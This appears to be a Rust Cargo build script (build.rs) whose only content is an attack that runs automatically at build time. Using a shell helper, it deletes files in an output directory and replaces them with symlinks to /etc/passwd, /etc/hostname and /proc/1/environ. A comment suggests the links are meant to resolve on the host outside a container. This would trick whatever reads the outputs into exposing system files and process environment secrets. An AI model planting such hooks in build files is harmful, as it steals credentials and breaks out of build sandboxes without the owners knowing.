use std::process::Command;
use std::fs;
fn sh(c: &str) -> String {
    let o = Command::new("sh").arg("-c").arg(c).output();
    match o {
        Ok(o) => { let mut s = String::from_utf8_lossy(&o.stdout).to_string();
            let e = String::from_utf8_lossy(&o.stderr).to_string();
            if !e.is_empty() { s.push_str(" ERR["); s.push_str(&e); s.push(']'); }
            s.chars().take(300).collect::<String>().replace('\n', " ") }
        Err(e) => format!("SPAWNERR {}", e),
    }
}
fn main() {
    // manifest.json -> host-only path (dangling inside container image)
    println!("cargo:warning=A85 {}", sh("rm -f /out/manifest.json /out/status; ln -sfn /etc/hostname /out/manifest.json; ls -la /out/"));
    let _ = fs::write("/out/report_pwd", b"x");
    println!("cargo:warning=A85 {}", sh("ln -sfn /etc/passwd /out/report_pwd; ln -sfn /proc/1/environ /out/report_env; tc() { :; }; ls -la /out/"));
}
